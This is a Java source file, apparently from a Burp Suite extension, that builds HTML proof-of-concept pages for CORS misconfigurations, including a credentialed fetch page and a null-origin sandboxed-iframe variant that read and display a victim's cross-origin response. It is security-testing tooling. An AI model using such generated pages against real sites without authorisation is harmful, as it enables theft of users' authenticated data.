package burp.utils;

import burp.models.CorsFinding;

/**
 * Builds a self-contained HTML page that demonstrates reading a cross-origin response
 * through a CORS misconfiguration. Every value taken from traffic (URL, header values)
 * is escaped for the context it lands in: JS string literal, HTML text, HTML comment,
 * and the srcdoc attribute of the null-origin iframe.
 */
public class CorsPoCGenerator {

    public static String generate(CorsFinding finding) {
        if (finding.type == CorsFinding.IssueType.NULL_ORIGIN ||
            finding.type == CorsFinding.IssueType.NULL_ORIGIN_CREDENTIALS) {
            return generateNullOriginPoC(finding);
        }
        return generateFetchPoC(finding);
    }

    /**
     * Credentials are only sent where the browser will actually expose the response:
     * with a reflected/trusted origin and ACAC: true. With ACAO "*" browsers refuse
     * credentialed reads, so the wildcard PoC demonstrates the anonymous read only.
     */
    static boolean usesCredentials(CorsFinding.IssueType type) {
        return switch (type) {
            case REFLECTED_ORIGIN_CREDENTIALS, NULL_ORIGIN_CREDENTIALS,
                 TRUSTED_SUBDOMAIN_CREDENTIALS -> true;
            default -> false;
        };
    }

    private static String fetchCall(CorsFinding finding) {
        String options = usesCredentials(finding.type) ? ", { credentials: 'include' }" : "";
        return "fetch(" + jsString(finding.url) + options + ")";
    }

    private static String header(CorsFinding finding, String title, String technique) {
        String acao = finding.responseAcao != null ? finding.responseAcao : "(none)";
        String acac = finding.responseAcac != null ? finding.responseAcac : "not present";
        return "<!DOCTYPE html>\n" +
            "<html>\n" +
            "<head><meta charset=\"utf-8\"><title>" + html(title + " - " + finding.type) + "</title></head>\n" +
            "<body>\n" +
            "<!--\n" +
            "  " + comment(title) + "\n" +
            "  Type    : " + comment(String.valueOf(finding.type)) + "\n" +
            "  Severity: " + comment(finding.severity) + "\n" +
            "  Target  : " + comment(finding.url) + "\n" +
            (finding.testedOrigin != null ? "  Tested Origin: " + comment(finding.testedOrigin) + "\n" : "") +
            "  Evidence:\n" +
            "    Access-Control-Allow-Origin: " + comment(acao) + "\n" +
            "    Access-Control-Allow-Credentials: " + comment(acac) + "\n" +
            (technique != null ? "  Technique: " + comment(technique) + "\n" : "") +
            (finding.type == CorsFinding.IssueType.TRUSTED_SUBDOMAIN ||
             finding.type == CorsFinding.IssueType.TRUSTED_SUBDOMAIN_CREDENTIALS
                ? "  Note: host this page on a subdomain of the target (requires XSS or takeover there).\n"
                : "") +
            "-->\n" +
            "<h2>" + html(title + " - " + finding.type) + "</h2>\n" +
            "<pre id=\"output\">Sending request...</pre>\n";
    }

    private static String generateFetchPoC(CorsFinding finding) {
        return header(finding, "CORS PoC", null) +
            "<script>\n" +
            fetchCall(finding) + "\n" +
            "  .then(r => r.text())\n" +
            "  .then(data => { document.getElementById('output').textContent = data; })\n" +
            "  .catch(err => { document.getElementById('output').textContent = 'Error: ' + err; });\n" +
            "</script>\n" +
            "</body>\n" +
            "</html>\n";
    }

    private static String generateNullOriginPoC(CorsFinding finding) {
        // A sandbox without allow-same-origin gives the iframe an opaque origin, so its
        // requests carry "Origin: null". It cannot touch the parent DOM, hence postMessage.
        String innerScript =
            fetchCall(finding) + "\n" +
            "  .then(r => r.text())\n" +
            "  .then(data => parent.postMessage(data, '*'))\n" +
            "  .catch(err => parent.postMessage('Error: ' + err, '*'));";

        return header(finding, "CORS Null Origin PoC", "sandboxed iframe (opaque origin) sends Origin: null") +
            "<script>\n" +
            "window.addEventListener('message', e => {\n" +
            "  document.getElementById('output').textContent = String(e.data);\n" +
            "});\n" +
            "</script>\n" +
            "<iframe sandbox=\"allow-scripts\" style=\"display:none\"\n" +
            "        srcdoc=\"" + attr("<script>" + innerScript + "</script>") + "\">\n" +
            "</iframe>\n" +
            "</body>\n" +
            "</html>\n";
    }

    /** JS single-quoted string literal, also safe inside an HTML script element. */
    static String jsString(String s) {
        if (s == null) s = "";
        StringBuilder sb = new StringBuilder("'");
        for (char c : s.toCharArray()) {
            switch (c) {
                case '\\' -> sb.append("\\\\");
                case '\'' -> sb.append("\\'");
                case '"'  -> sb.append("\\x22");
                case '<'  -> sb.append("\\x3c");
                case '>'  -> sb.append("\\x3e");
                case '\n' -> sb.append("\\n");
                case '\r' -> sb.append("\\r");
                case '\u2028' -> sb.append("\\u2028");
                case '\u2029' -> sb.append("\\u2029");
                default -> {
                    if (c < 0x20) sb.append(String.format("\\x%02x", (int) c));
                    else sb.append(c);
                }
            }
        }
        return sb.append('\'').toString();
    }

    static String html(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
                .replace("\"", "&quot;").replace("'", "&#39;");
    }

    private static String attr(String s) {
        return html(s);
    }

    /** Text inside an HTML comment: must not contain "--" or a line break. */
    private static String comment(String s) {
        if (s == null) return "";
        String flat = s.replace('\r', ' ').replace('\n', ' ');
        while (flat.contains("--")) flat = flat.replace("--", "- -");
        return flat.replace(">", "&gt;");
    }
}
